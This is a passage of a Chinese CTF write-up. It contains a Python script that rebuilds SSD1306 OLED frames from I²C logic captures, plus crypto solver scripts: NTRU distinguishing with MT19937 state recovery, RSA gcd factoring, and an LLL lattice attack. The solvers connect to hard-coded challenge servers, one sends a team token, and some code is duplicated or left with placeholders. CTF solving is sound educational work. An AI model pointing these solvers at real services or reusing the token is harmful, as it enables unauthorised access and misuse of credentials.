logic samples for an I²C bus driving an SSD1306 OLED display, and
reconstructs all frames shown on the display. It can detect multiple
frames by monitoring display update patterns and address resets.
The resulting images are saved in their original orientation.

Usage:

 python3 extract_logo.py /path/to/LegacyOLED.sr

If no path is supplied, the script defaults to ``LegacyOLED.sr`` in
the current working directory. If multiple frames are detected, they
are saved as ``output_001.png``, ``output_002.png``, etc. If only
one frame is found, it's saved as ``output.png``.
"""

import sys
import zipfile
from collections import deque
from typing import List, Tuple

import numpy as np # type: ignore
from PIL import Image # type: ignore

def read_logic_data(sr_path: str) -> np.ndarray:
 """Extract raw sample data from a Sigrok ``.sr`` archive.

 The ``.sr`` format is a zip archive containing one or more
 ``logic-X-Y`` files where ``X`` is the device index and ``Y`` is
 the file index. For Saleae captures there is usually a single
 ``logic-1-1`` file containing the captured digital samples. Each
 sample is one byte wide with each bit representing a logic channel.

 Args:
 sr_path: Path to the ``.sr`` archive on disk.

 Returns:
 A 1‑D numpy array of type ``uint8`` containing the raw
 samples.
 """
 with zipfile.ZipFile(sr_path, 'r') as zf:
 # Attempt to locate the logic capture file. The capture file
 # names often follow the pattern ``logic-<device>-<segment>``.
 logic_files = [n for n in zf.namelist() if n.startswith('logic-')]
 if not logic_files:
 raise FileNotFoundError("No logic data found in archive")
 # Use the first logic file found.
 logic_name = sorted(logic_files)[0]
 with zf.open(logic_name) as f:
 data = f.read()
 return np.frombuffer(data, dtype=np.uint8)

def decode_transmissions(samples: np.ndarray) -> List[Tuple[List[int], List[int]]]:
 """Decode I²C start/stop conditions and read data/command bytes.

 Each sample byte contains up to eight logic channels. This
 function assumes channel 0 is SDA and channel 1 is SCL. It
 detects I²C start (falling SDA while SCL high) and stop (rising
 SDA while SCL high) conditions, then samples SDA on SCL rising
 edges. Bits are grouped into bytes and acknowledge bits are
 recorded separately. Each transmission returns the list of
 captured bytes along with a list of ack bits.

 Args:
 samples: A 1‑D numpy array of uint8 representing raw logic
 samples.

 Returns:
 A list of tuples ``(data_bytes, ack_bits)``. ``data_bytes``
 contains the decoded bytes for one I²C transaction starting at
 a start condition and ending at a stop condition. Ack bits
 correspond to every ninth sampled bit (after each byte).
 """
 # Extract SDA and SCL from bit0 and bit1 respectively.
 sda = (samples & 0x01).astype(np.uint8)
 scl = ((samples >> 1) & 0x01).astype(np.uint8)

 transmissions: List[Tuple[List[int], List[int]]] = []
 bits: List[int] = []
 ack_bits: List[int] = []
 collecting = False
 ack_next = False
 bit_count = 0
 prev_sda = int(sda[0])
 prev_scl = int(scl[0])

 def flush_bits() -> None:
 """Convert accumulated bits to bytes and append to transmissions."""
 if not bits:
 return
 byte_list: List[int] = []
 # group bits into 8‑bit bytes, ignoring any incomplete byte
 for j in range(0, len(bits), 8):
 if j + 8 <= len(bits):
 b = 0
 for bit in bits[j:j + 8]:
 b = (b << 1) | bit
 byte_list.append(b)
 transmissions.append((byte_list, ack_bits.copy()))

 for i in range(1, len(samples)):
 csda = int(sda[i])
 cscl = int(scl[i])
 # Detect I²C start: SDA falling while SCL high
 if prev_sda == 1 and csda == 0 and cscl == 1:
 if collecting:
 flush_bits()
 # Reset accumulators for new transmission
 bits.clear()
 ack_bits.clear()
 bit_count = 0
 ack_next = False
 collecting = True
 # Detect I²C stop: SDA rising while SCL high
 if collecting and prev_sda == 0 and csda == 1 and cscl == 1:
 flush_bits()
 bits.clear()
 ack_bits.clear()
 bit_count = 0
 ack_next = False
 collecting = False
 # On SCL rising edge, sample SDA bit
 if collecting and prev_scl == 0 and cscl == 1:
 if ack_next:
 ack_bits.append(csda)
 ack_next = False
 bit_count = 0
 else:
 bits.append(csda)
 bit_count += 1
 if bit_count == 8:
 # The next sampled bit will be an ACK
 ack_next = True
 prev_sda = csda
 prev_scl = cscl
 # Flush any remaining bits at the end of file
 if collecting and bits:
 flush_bits()
 return transmissions

def analyze_transmissions(transmissions: List[Tuple[List[int], List[int]]]) -> None:
 """分析I²C传输模式以帮助理解帧结构"""
 print("\n=== 传输分析 ===")
 data_transmissions = 0
 cmd_transmissions = 0

 for i, (byte_list, _ack) in enumerate(transmissions):
 if not byte_list or byte_list[0] != 0x78:
 continue

 if len(byte_list) < 2:
 continue

 ctrl = byte_list[1]
 if ctrl == 0x40: # 数据传输
 data_transmissions += 1
 if len(byte_list) > 10: # 大数据包
 print(f"传输 {i}: 数据包 (长度: {len(byte_list)-2})")
 elif ctrl in (0x00, 0x80): # 命令传输
 cmd_transmissions += 1
 cmds = byte_list[2:]
 if cmds:
 cmd_str = " ".join(f"0x{cmd:02X}" for cmd in cmds[:5])
 if len(cmds) > 5:
 cmd_str += "..."
 print(f"传输 {i}: 命令 [{cmd_str}]")

 print(f"总计: {cmd_transmissions} 个命令传输, {data_transmissions} 个数据传输")
 print("=" * 40)

def parse_display_memory_frames(transmissions: List[Tuple[List[int], List[int]]]) -> List[np.ndarray]:
 """Reconstruct multiple SSD1306 display memory frames from I²C transmissions.

 This function interprets the I²C command and data streams to
 emulate the SSD1306's page addressing mode and extracts multiple frames.
 It handles column addressing (``0x21``), page addressing (``0x22``), memory
 addressing mode (``0x20``), lower and upper nibble column
 addresses (``0x00``–``0x0F`` and ``0x10``–``0x1F``), and page
 start address commands (``0xB0``–``0xB7``). Commands that take
 extra parameters are skipped appropriately. Data packets (control
 byte ``0x40``) write bytes into the emulated display memory.

 Args:
 transmissions: A list of decoded transmissions as returned by
 ``decode_transmissions``.

 Returns:
 A list of ``(8, 128)`` numpy arrays of type ``uint8`` representing
 multiple frames of raw display memory (8 pages × 128 columns each).
 """
 # Memory addressing modes (only page mode is used in this capture).
 ADDR_MODE_HORIZONTAL = 0
 ADDR_MODE_VERTICAL = 1
 ADDR_MODE_PAGE = 2

 frames: List[np.ndarray] = []

 # Display RAM: 8 pages (rows of 8 pixels) × 128 columns.
 mem = np.zeros((8, 128), dtype=np.uint8)
 memory_mode = ADDR_MODE_PAGE

 # Current addressing state
 col_start = 0
 col_end = 127
 page_start = 0
 page_end = 7
 col_ptr = 0
 page_ptr = 0

 # Commands that consume one parameter following the opcode.
 one_param_cmds = {0x81, 0x8D, 0xD3, 0xD5, 0xA8, 0xDA, 0xDB}
 # Commands that take no parameters and don't affect addressing
 no_param_cmds = {
 0xA0, 0xA1, 0xA4, 0xA5, 0xA6, 0xA7,
 0xAF, 0xAE, 0xC0, 0xC8,
 0x25, 0x26,
 }

 # Frame detection variables
 frame_started = False
 data_written = False

 def save_current_frame():
 """保存当前帧到frames列表"""
 nonlocal mem, data_written
 if data_written:
 frames.append(mem.copy())
 data_written = False
 print(f"检测到第 {len(frames)} 帧")

 def is_frame_start_command(cmds_list):
 """检测是否为帧开始的命令序列"""
 if not cmds_list:
 return False
 # 常见的帧开始模式
 if len(cmds_list) >= 3:
 # 检查是否有地址设置命令
 if (0x21 in cmds_list[:3] or # 列地址
 0x22 in cmds_list[:3] or # 页地址 
 any(0xB0 <= cmd <= 0xB7 for cmd in cmds_list[:3])): # 页开始地址
 return True
 return False

 for byte_list, _ack in transmissions:
 if not byte_list:
 continue
 # First byte is the 7‑bit address plus R/W bit (0x78 for write)
 if byte_list[0] != 0x78:
 continue
 # Second byte is the control byte (0x00/0x80 for command, 0x40 for data)
 ctrl = byte_list[1]
 if ctrl in (0x00, 0x80):
 cmds = deque(byte_list[2:])
 cmd_list = list(cmds) # 保存完整命令列表用于分析

 # 检查是否为帧开始命令序列
 if is_frame_start_command(cmd_list) and data_written:
 save_current_frame()

 while cmds:
 cmd = cmds.popleft()
 # 设置列地址范围
 if cmd == 0x21 and len(cmds) >= 2:
 col_start = cmds.popleft()
 col_end = cmds.popleft()
 col_ptr = col_start
 continue
 # 设置页地址范围
 if cmd == 0x22 and len(cmds) >= 2:
 page_start = cmds.popleft()
 page_end = cmds.popleft()
 page_ptr = page_start
 continue
 # Set memory addressing mode
 if cmd == 0x20 and cmds:
 memory_mode = cmds.popleft()
 continue
 # Lower nibble of column address
 if 0x00 <= cmd <= 0x0F:
 col_ptr = (col_ptr & 0xF0) | cmd
 continue
 # Upper nibble of column address
 if 0x10 <= cmd <= 0x1F:
 col_ptr = ((cmd & 0x0F) << 4) | (col_ptr & 0x0F)
 continue
 # Set page start address
 if 0xB0 <= cmd <= 0xB7:
 new_page = cmd & 0x0F
 # 更灵敏的帧检测：任何页地址重置都可能是新帧
 if new_page == 0 and data_written and page_ptr != 0:
 save_current_frame()
 page_ptr = new_page
 continue
 # Skip one parameter if necessary
 if cmd in one_param_cmds and cmds:
 cmds.popleft()
 continue
 # Ignore commands that have no parameters and do not affect addressing
 if cmd in no_param_cmds:
 continue
 # For any unrecognised command, do nothing
 # It may be part of an init sequence we don't need to emulate
 elif ctrl == 0x40:
 # Data bytes follow; write them into display memory
 for d in byte_list[2:]:
 if 0 <= page_ptr < 8 and 0 <= col_ptr < 128:
 mem[page_ptr, col_ptr] = d
 data_written = True
 # Increment pointers according to addressing mode
 if memory_mode == ADDR_MODE_PAGE:
 col_ptr += 1
 if col_ptr > col_end:
 col_ptr = col_start
 page_ptr += 1
 if page_ptr > page_end:
 page_ptr = page_start
 elif memory_mode == ADDR_MODE_HORIZONTAL:
 col_ptr += 1
 if col_ptr > col_end:
 col_ptr = col_start
 page_ptr += 1
 if page_ptr > page_end:
 page_ptr = page_start
 elif memory_mode == ADDR_MODE_VERTICAL:
 page_ptr += 1
 if page_ptr > page_end:
 page_ptr = page_start
 col_ptr += 1
 if col_ptr > col_end:
 col_ptr = col_start
 # Other control values are unexpected; ignore

 # 保存最后一帧
 if data_written:
 save_current_frame()

 return frames

def mem_to_pixels(mem: np.ndarray, lsb_top: bool = True) -> np.ndarray:
 """Convert display RAM to a bitmap of pixels.

 Args:
 mem: A 2‑D array of shape ``(8, 128)`` representing the SSD1306
 display memory, where each entry is a byte whose bits map to
 eight vertical pixels.
 lsb_top: If True, the least‑significant bit of each byte
 corresponds to the topmost pixel within a page. Set to
 False to map the most‑significant bit to the top.

 Returns:
 A 2‑D numpy array of shape ``(64, 128)`` containing binary
 pixel values (0 or 1).
 """
 height, width = 64, 128
 pixels = np.zeros((height, width), dtype=np.uint8)
 for page in range(8):
 for col in range(width):
 byte = int(mem[page, col])
 for bit in range(8):
 row = page * 8 + bit
 if lsb_top:
 bit_val = (byte >> bit) & 0x01
 else:
 bit_val = (byte >> (7 - bit)) & 0x01
 pixels[row, col] = bit_val
 return pixels

def save_image(pixels: np.ndarray, out_path: str, rotate_clockwise: bool = True) -> None:
 """Save a pixel array as a PNG image.

 The image is rotated 90 degrees clockwise by default, which
 matches the orientation shown on the device. The pixel values are
 scaled to 0–255.

 Args:
 pixels: A 2‑D numpy array of 0/1 values.
 out_path: Path where the PNG should be saved.
 rotate_clockwise: If True, rotate the image 90 degrees
 clockwise before saving.
 """
 # Rotate if requested
 img_arr = pixels
 if rotate_clockwise:
 # numpy.rot90 with -1 rotates 90° clockwise
 img_arr = np.rot90(img_arr, -1)
 img = Image.fromarray((img_arr * 255).astype(np.uint8))
 img.save(out_path)

def save_multiple_frames(frames: List[np.ndarray], base_name: str = 'frame', rotate_clockwise: bool = False) -> List[str]:
 """保存多个帧为PNG图像文件.

 Args:
 frames: 包含多个显示内存帧的列表
 base_name: 输出文件的基础名称
 rotate_clockwise: 是否顺时针旋转90度

 Returns:
 保存的文件路径列表
 """
 saved_files = []
 for i, mem in enumerate(frames):
 # Convert to bitmap (LSB at top of each byte)
 pixels = mem_to_pixels(mem, lsb_top=True)
 # Generate filename
 if len(frames) == 1:
 filename = f'{base_name}.png'
 else:
 filename = f'{base_name}_{i+1:03d}.png'
 # Save the image
 save_image(pixels, filename, rotate_clockwise=rotate_clockwise)
 saved_files.append(filename)
 return saved_files

def main(argv: List[str]) -> None:
 if len(argv) > 1:
 sr_path = argv[1]
 else:
 sr_path = 'LegacyOLED.sr'

 print(f'正在处理文件: {sr_path}')

 # Read raw samples from the .sr file
 samples = read_logic_data(sr_path)
 print(f'读取到 {len(samples)} 个样本')

 # Decode I²C transmissions
 transmissions = decode_transmissions(samples)
 print(f'解码到 {len(transmissions)} 个I²C传输')

 # Analyze transmissions to understand frame patterns
 analyze_transmissions(transmissions)

 # Reconstruct multiple display memory frames
 frames = parse_display_memory_frames(transmissions)

 if not frames:
 print('未检测到任何帧数据')
 return

 print(f'总共检测到 {len(frames)} 帧')

 # Save all frames
 saved_files = save_multiple_frames(frames, base_name='output', rotate_clockwise=False)

 print('保存的文件:')
 for filename in saved_files:
 print(f' - {filename}')

 # 兼容性：如果只有一帧，也保存为output.png
 if len(frames) == 1 and saved_files[0] != 'output.png':
 pixels = mem_to_pixels(frames[0], lsb_top=True)
 save_image(pixels, 'output.png', rotate_clockwise=False)
 print(' - output.png (兼容性副本)')

if __name__ == '__main__':
 main(sys.argv)
```

获得图片

lsb一下就行了

## 问卷调查

## 签到

flag{我已阅读参赛须知，并遵守比赛规则。}

# CRYPTO

## Blurred

n太大，没法格基规约，考虑把问题转换成一个判定问题去打随机数

在x+1的子环下，原NTRU问题可判

```
from Pwn4Sage.pwn import *
from tqdm import trange
context.log_level = 'error'

q = 1342261
n = 1031
PR = PolynomialRing(Zmod(q), "x")
x = PR.gens()[0]
Q = PR.quotient(x**n + 1)

def judge(h1, h2):
 mark = 1

 t1 = int((h1).lift()%(x+1))
 t2 = int((h2).lift()%(x+1))

 for i in range(-200, 0):
 tt1 = (t1 * i) % q
 tt2 = (t2 * i) % q
 if min(tt1, q - int(tt1)) < 100 and min(tt2, q - int(tt2)) < 100:
 mark = 0
 break
 for i in range(1, 200):
 tt1 = (t1 * i) % q
 tt2 = (t2 * i) % q
 if min(tt1, q - int(tt1)) < 100 and min(tt2, q - int(tt2)) < 100:
 mark = 0
 break
 return mark
re = remote('', )

bit = []
for i in trange(20000):
 re.sendline(b'1')
 re.recvuntil(b'Hints:')
 pk = re.recvline().split(b'] [')
 pk1, pk2 = Q(eval(pk[0] + b']')), Q(eval(b'[' + pk[1]))
 bit.append(judge(pk1, pk2))

re.sendline(b'2')
re.recvuntil(b'Flag:')
c = eval(re.recvline())
print(c)

re.sendline(b'2')
re.recvuntil(b'Flag:')
c = eval(re.recvline())
print(c)
```

既然NTRU问题已经可判，可根据每轮的结果恢复getrandbits1，然后对mt19937进行state的恢复，恢复以后就可以对AES进行解密了

```
from Pwn4Sage.pwn import *
from tqdm import trange
context.log_level = 'error'

q = 1342261
n = 1031
PR = PolynomialRing(Zmod(q), "x")
x = PR.gens()[0]
Q = PR.quotient(x**n + 1)

def judge(h1, h2):
 mark = 1

 t1 = int((h1).lift()%(x+1))
 t2 = int((h2).lift()%(x+1))

 for i in range(-200, 0):
 tt1 = (t1 * i) % q
 tt2 = (t2 * i) % q
 if min(tt1, q - int(tt1)) < 200 and min(tt2, q - int(tt2)) < 200:
 mark = 0
 break
 for i in range(1, 200):
 tt1 = (t1 * i) % q
 tt2 = (t2 * i) % q
 if min(tt1, q - int(tt1)) < 200 and min(tt2, q - int(tt2)) < 200:
 mark = 0
 break
 return mark
re = remote('47.93.103.116', 32820)

bit = []
for i in trange(20000):
 re.sendline(b'1')
 re.recvuntil(b'Hints:')
 pk = re.recvline().split(b'] [')
 pk1, pk2 = Q(eval(pk[0] + b']')), Q(eval(b'[' + pk[1]))
 bit.append(judge(pk1, pk2))

re.sendline(b'2')
re.recvuntil(b'Flag:')
c = eval(re.recvline())
print(c)

re.sendline(b'2')
re.recvuntil(b'Flag:')
c = eval(re.recvline())
print(c)
from Crypto.Util.number import *
from random import *
import random
from Crypto.Cipher import AES
from Crypto.Hash import SHA256
from Crypto.Util.Padding import pad
from tqdm import *

######################################################### part1 recover MT and get seed
RNG = Random()

def construct_a_row(RNG):
 row = []
 for i in range(20000):
 row += [RNG.getrandbits(1)]
 return row

L = []
for i in trange(19968):
 state = [0]*624
 temp = "0"*i + "1"*1 + "0"*(19968-1-i)
 for j in range(624):
 state[j] = int(temp[32*j:32*j+32],2)

 RNG.setstate((3,tuple(state+[624]),None))
 if i >= 1 and i <= 31:
 a = construct_a_row(RNG)
 assert matrix(a) == 0
 continue
 RNG.setstate((3,tuple(state+[624]),None))
 L.append(construct_a_row(RNG))

L = Matrix(GF(2),L)
R = bit

R = vector(GF(2),R)

print('[+] rank: ', L.rank())
s = L.solve_left(R)
init = str(s[0]) + '0' * 31 + "".join(list(map(str,s[1:])))
state = []
for i in range(624):
 state.append(int(init[32*i:32*i+32],2))

RNG1 = Random()
RNG1.setstate((3,tuple(state+[624]),None))

######################################################### part2 set seed and recover shuffle
for i in range(20000):
 a = RNG1.getrandbits(1)
 assert a == bit[i]

SHA = SHA256.new()
SHA.update(str(RNG1.getrandbits(256)).encode())
KEY = SHA.digest()
cipher = AES.new(KEY, AES.MODE_ECB)
print(cipher.decrypt(b''))
```

## check-little

n和c有公约数，因此对n和c进行gcd，就可以把n给分解

```
from gmpy2 import iroot
from Crypto.Util.number import *
from Crypto.Util.Padding import pad
from Crypto.Cipher import AES

N = 18795243691459931102679430418438577487182868999316355192329142792373332586982081116157618183340526639820832594356060100434223256500692328397325525717520080923556460823312550686675855168462443732972471029248411895298194999914208659844399140111591879226279321744653193556611846787451047972910648795242491084639500678558330667893360111323258122486680221135246164012614985963764584815966847653119900209852482555918436454431153882157632072409074334094233788430465032930223125694295658614266389920401471772802803071627375280742728932143483927710162457745102593163282789292008750587642545379046283071314559771249725541879213
c = 10533300439600777643268954021939765793377776034841545127500272060105769355397400380934565940944293911825384343828681859639313880125620499839918040578655561456321389174383085564588456624238888480505180939435564595727140532113029361282409382333574306251485795629774577583957179093609859781367901165327940565735323086825447814974110726030148323680609961403138324646232852291416574755593047121480956947869087939071823527722768175903469966103381291413103667682997447846635505884329254225027757330301667560501132286709888787328511645949099996122044170859558132933579900575094757359623257652088436229324185557055090878651740
iv = b'\x91\x16\x04\xb9\xf0RJ\xdd\xf7}\x8cW\xe7n\x81\x8d'
ciphertext = 0xbf87027bc63e69d3096365703a6d47b559e0364b1605092b6473ecde6babeff2

p = gcd(c, N)
q = N // p
d = inverse_mod(3, (q-1)*(p-1))
key = pow(c, d, N)
print(key)

ciphertext = AES.new(key = long_to_bytes(key)[:16], iv = iv, mode = AES.MODE_CBC).decrypt(long_to_bytes(ciphertext))
print(ciphertext)
```

## sk

给了一个多项式乘法，先生成度为2的f多项式和h多项式，做

$$P=f(b_1,b_2),Q=h(b_1,b_2) $$

生成大整数，有

$$P=R_1P\mod S_1\\ Q=R_2Q\mod S_2 $$

加密阶段生成随机数ui，有

$$PP=\sum_i\sum_j[(u_i*\text{pt}^j)\%p]P_{i,j} $$

这选项一有用吗？？他调用了一个encrypt进行加密，加密的是我们指定的msg，但我们已经有公钥了，我们自己也能做到这一点那么考虑调用两次op2，其作用为可以使用我们给的参数进行DIYdecrypt。op2感觉也没实际作用，因为我们可以在自己的本地进行同样的运算那就只能根据pk恢复sk了。

定位到PP = PP + P[i][j] (u pt**j % p)，其%p的参数在与S的规模相比是小整数，因此可以使用格基约化进行求解。

求解之后，只需要调用py程序再生成一次enc就可以通过验证

```
from re import findall
import time
from Pwn4Sage.pwn import *
context.log_level = 'debug'

def solvem(P, Q, PP, QQ, p):
 m = block_matrix([[matrix(P + [PP]).T * 2^1000, matrix(Q + [QQ]).T * 2^1000, 1]])

 m[:,-1] *= 2^256
 m = m.LLL()
 for i in m.LLL():
 if i[-1] == 2 ^ 256 or i[-1] == -2 ^ 256:
 ans = i
 if not ans:
 return 0

 U = ans.list()[2:-1]
 if (U[4] / U[3] - U[5] / U[4])%p == 0:
 return int((U[5] / U[4])%p)

 for i in range(25):
 index1, index2 = int(i%5), i // 5
 nowa = ans + (index1 - 2) * m[0] + (index2 - 2) * m[1] 
 U = (nowa).list()[2:-1]
 if (U[4] / U[3] - U[5] / U[4])%p == 0:
 return int((U[5] / U[4])%p)

re = remote('47.104.146.31', 7777)
re.recvuntil(b'team token:')
re.sendline(b'icq7f5964acc4a3cf14f31a55df4ae9e')
pk = eval(re.recvline())
enc_ticket = eval(re.recvline())
PP, QQ, P, Q, p = enc_ticket[0], enc_ticket[1], pk[0][0] + pk[0][1], pk[1][0] + pk[1][1], pk[2]

m = solvem(P, Q, PP, QQ, p)
print(m, p)
enc_ticket, f, h, R1, S1, R2, S2 = eval(input())

re.recvuntil(b'op>')
re.sendline(b'2')
re.recvuntil(b'ct:')
re.sendline(f'{enc_ticket[0]} {enc_ticket[1]}'.encode())
re.recvuntil(b'your f:')
re.sendline(f'{f[0]} {f[1]}'.encode())
re.recvuntil(b'your h:')
re.sendline(f'{h[0]} {h[1]}'.encode())
re.recvuntil(b'your R1 S1:')
re.sendline(f'{R1} {S1}'.encode())
re.recvuntil(b'your R2 S2:')
re.sendline(f'{R2} {S2}'.encode())
re.recvline()
re.recvline()
re.recvline()
re.close()
from random import randint
from Crypto.Util.number import getPrime, inverse, long_to_bytes, bytes_to_long
from math import gcd
import signal
flag = 'flag{123}'

def gen_coprime_num(pbits):
 lbits = 2 * pbits + 8
 lb = 2**lbits
 ub = 2**(lbits + 1)
 while True:
 r = randint(lb, ub)
 s = randint(lb, ub)
 if gcd(r, s) == 1:
 return r, s

def mult_mod(A, B, p):
 result = [0] * (len(A) + len(B) - 1)
 for i in range(len(A)):
 for j in range(len(B)):
 result[i + j] = (result[i + j] + A[i] * B[j]) % p

 return result

def gen_key(p):
 f = [randint(1, 2**128) for i in ":)"]
 h = [randint(1, 2**128) for i in ":("]

 R1, S1 = gen_coprime_num(p.bit_length())
 R2, S2 = gen_coprime_num(p.bit_length())

 B = [[randint(1, p - 1) for i in ":("] for j in ":)"]

 P = []
 for b in B:
 P.append(mult_mod(f, b, p))

 Q = []
 for b in B:
 Q.append(mult_mod(h, b, p))

 for i in range(len(P)):
 for j in range(len(P[i])):
 P[i][j] = P[i][j] * R1 % S1
 Q[i][j] = Q[i][j] * R2 % S2

 sk = [(R1, S1), (R2, S2), f, h, p]
 pk = [P, Q, p]

 return sk, pk

def encrypt(pk, pt):
 P, Q, p = pk

 PP = 0
 QQ = 0
 U = []
 for i in range(len(P)):
 u = randint(1, p)
 for j in range(len(P[0])):
 U.append((u * pt**j % p))
 PP = PP + P[i][j] * (u * pt**j % p)
 QQ = QQ + Q[i][j] * (u * pt**j % p)

 return PP, QQ, U

def decrypt(sk, ct):
 RS1, RS2, f, h, p = sk
 R1, S1 = RS1
 R2, S2 = RS2

 P, Q = ct
 invR1 = inverse(R1, S1)
 invR2 = inverse(R2, S2)
 P = (P * invR1 % S1) % p
 Q = (Q * invR2 % S2) % p

 f0q = f[0] * Q % p
 f1q = f[1] * Q % p
 h0p = h[0] * P % p
 h1p = h[1] * P % p

 a = f1q + p - h1p % p
 b = f0q + p - h0p % p

 pt = -b * inverse(a, p) % p
 pt = long_to_bytes(pt)

 return pt

def gen_enc(m, p):

 sk, pk = gen_key(p)
 enc_ticket = encrypt(pk, m)

 P, Q, p = pk
 RS1, RS2, f, h, p = sk
 R1, S1 = RS1
 R2, S2 = RS2
 return [enc_ticket, f, h, R1, S1, R2, S2]

m, p = eval(input())
print(gen_enc(m, p))
```

## ezran

原题https://tangcuxiaojikuai.xyz/post/69eaef2e.html，脚本改了之后发现不满秩，秩为19937，因此在kernel中爆破，格式为特解加通解的线性组合

```
from Crypto.Util.number import *
from random import *
from tqdm import *

gift = 16849385141770358854871702979422161368376160804189313681677498894221020199480659648624111104018779931522069996249274601662215591228447808334425900604706446653006657853409164050625287354584761373306076742116592291016584922381972477155699649426634859963779995149860274617247247404356091865518255848730614717325342236930435743510649175384296679736608337273218794114306873460301031252740433646687256452761409246189086628211252469404553064548335157982971134585476387243107975609925784682441120025325741210994061007413745360942904176831588355139648483224821844011381469087917688168718087113157905883747163969565026519031820517874536118693507327138661184456810874091143276533170179351630247924616694035710583753969088314111999746323778726921208845561882902839614100565119654050352106633052250983860164594351133318511489219923880495540994405458010129976241656821927386185606396891577894169317676448985593883969825636414448817968921197886566766496097487881540764361728222753222145079322777083890018153868732891942645035360308104651439105646159161621617400956482884370759122795489178670335075922427792631880980891641024767489794167042224096314847395345655882172874912362620002767119198224769367932060718358929952820670419460176417757249636054423376845033473571213013026758134047333135395919008874258449461320862118599063261986014140541191236243272831432239381838584889790410737283418685271697081609000853516144803442399004191600964813738034372529083677532611411027429774948327594036862547700375874633520580497739982015674598146567483023419973924832314992005837532418914409844904051016560559945820374111152247094711973042854736669177071549941341336752974351526670434970414189334220565326120757363839451704837108602693544907640413193857182951628543866464305270512934617162030509463351011353201251808046241679392781857650965819514584224668174769516950203081950938363520228071701457766449983424319729562767601886548371453782038817776699213279812919149491180457046981846520077773440318426554315907126336875531739525555462384064794042157234814609828863682769103646923765204043800849013244840592026957678651519690999180878819066331460971856797741875610633688780122863104210170715059077891765302269833103810666343741928886773123843897485782651231764442382501548299550274804820658726970832922080851232308647909351668232399594315959415368981595371634404119937098161184857911940883341594856205981421090581882476836194319098881546105436296929717025086828310643190880496936457076789827694235558858620153732832955549293397534715784550746719352530884283892285395218595146558556437108468996701359975660066918045067190696920727780823692405545445632304862421029210001038441625559264953764736457665917015062558432335212324716819863822661916302768854058164869660469072420514820630607874393068096125222241306930892423801305354894945624082909523371688461499234876777035390278519422900554979011081806769707930040083297507632118183494860805802942798414441269031323662883227325111917292052701664646230038427981256085119541180790178612615381419753792931811653820766174973980225559232118556780333655052604675103182791840843627097141857361111027224452279732616850844097466947110270408615471246722976700741270848955299713433059996713685544064382319741625331850153325396117786183973456290696067717719129691543885953583938510173841230813306091381236267631170182789289582696780124705586801050851480388241191674061776333085148182135710936826659980072577229980218141301544505616609397346752512571318125095728654661087560814194092209774193086771921028453997703479437727604621686990819721974864239948167515942449826986251739600373420021657100356067257989055261474205222354098554016247885779668928054202472300681356733565490699219054160729691746706392167018974747297778878679798481376383303127328007968593802944665779885508358491445104989318104848402713922832408020461740036395798575018082557888628618530164976071794911449805993593023077675723226897078874392438474011394117708882511140205605856009124191740085458700380975832973536497682313789270994290602183125187512412701473824748661984492964088966680981254654548261640731281742826005315226500898092126933601437102773529947035874933369329987345862701449855150803627055863313040949101698034573781518985792619829405116700917730805019849566152188417311135128298323200252859754880840535920979350827679587840889810915748072182204376304850948776026091478739472479690013025966924932210455004305029584342605361914350635670188792613316139725231619166570397779737596878916642679860914294551872987882503941632014659055969892098073573492632682988774362861628377455070608476227519505023376824952839937022348048357317378968301595916295274740129920230061544449506071320721202900500478180539434884055669482677352338807110679522977518413711716934582563114938939333582247264020158232293441022703825813180459451573890694026094503910793198965381548263134407783358367474788213971672998245748427290792246129830269172218992778909300492795121415418561299810553814021876851883590764589361105150174299026396649634395435181266785133618416631557111778129476941777296817613392251312929021121633151034334561554858520338188587639745111705441520874652677293548631631228034678033955743490296606449039322359172616811261248518206038162514273940713638683869849359128522582963380659528850103192004484285896473593870951943059653145241831416793303109108824307859870592148954666223309888323781140155043584734442488487513669543272285425182365096732059378414458112299970739615931895381007129413308580757128669152299845475628876067278109512075615593480005366108515134952804294127102510562714122812131218378109352462830456302456872462100458318196511567702765453532950922362371183768300436816075534725127515284632071932478234471200514607153339147307935698350061419501100914804445445487370875693186912715618762897398289276626539762202277948275390963089560224954451615531310198322638201689626451403058848263163906141305652915933090454740646474068751864238171994711547235264296528445591653992018070368763693256961210328166277332164501640357308144255541547855526752261749538248626518949305667021062280664855713745670001048476452295990940389717969715998774334685291944133295102908819426664549505212909392273465369939309458477174082958252640001997464884573693668653016075410859302109440492482905876585508189787076748917399365205893037922378445612765143442171681308621046396995490841073642740163736831727031495289817023025662158537458325952168688186042861759607425517259800016688443351553522463391870470250697610695448989443898803547548247865922082601910972763699256460692942119971490026450577753455896976656725161814654856442179762925033281816150944978696975160765331214589656910429200525773129081675739483585260079856416279443712233196709600234049968603851451160426010820059989327498053553634808605644362135345034178592169677311528023705156104712891165852341882511585284314043344310752509132926811966118693637980889418979434228273092755833569923659113163971322369272739690176006349307089239765384553809343346175588128577773943800634561352766310104327035244109971644207262397925756628865267977601953616361793404307710234492402536306942642068803420619404889975290722307986281961632185166119955057009014450334327407062741917935793840428131939092122200451921355165663257274498759184718660770201670027793140946982736566681764465930910067253420878536516593594559710225676899770959850186559572023886010408378765026552179965728580187178863790707651694281265732393361855398720121523963405494366580639272069372500448812245540254157053895809176215485346941772367057164195399178839511899460621102836909080782665308590082346567554561936637748930577062496822247741835427943721657099059555927182798377479345410124747559100934579950291330774710095860591827447934879198622390287233188035594674270905320562153070083826303123495163136588877164152174176481819425850466432785517014710164134882139451582226473840834975192519170743028200101790638570167135235960113219478224204851100455567304600625433065242058792508357851885651266682649961030587206698575384593033556463726257743873627491351996122435554836980296217307160876336768129282910790038800870774364213696207388692864925242413855579824020220656977549009298384223055638169169788425220859668144880658253431694635637369745673490218754355200461567970333744204393827573604347045626182646190515757786266544839362423615389628565284479276067675395136107379371862030272936378314579868530128140245707549719516415667151987531673093015886098131023891370930276937767213904487189574798151582191383016711603657955082749021614641473171153960918202697112487822118356963214536505094687717878140146343357075022947481304171471777912444865912176134805210402914751803130054951398973428449464955878358713996076153772353656327064260339547016313498965781965192726749227729830324045796785045110792709454274262844756836859685109035100708351851346456090168149751921361473968152261759854233603401263419170451255117827530325515843811392546917937991187866410713200762466106740400858537882852568165606081230590832471118066840300057640467921064350999741917358827875407464931863657122723489042340765366247874577837831981571068514205371290527190416560295029618207650933571647834481153405718658016762703659345828941262936707368412318083986693286494486827972328144750032993762311751271770021296077943951755015094621770759657736342745717959994785496505638039050779471959559993056822267232235541652913080201222281861353754358813752240606200623125297939904123777101227364174324202508845648497403133075196927809297165943272969239129364078512745128215127218154894287298820209658340908007107796842312220896010110765787256764547548332316834672262438285991989460198389853764001073284973464760602069504563488411553052678971726772896459047954880257090259715350848010801508670571448111126493271110922429545948144408633538180576442624309778058512358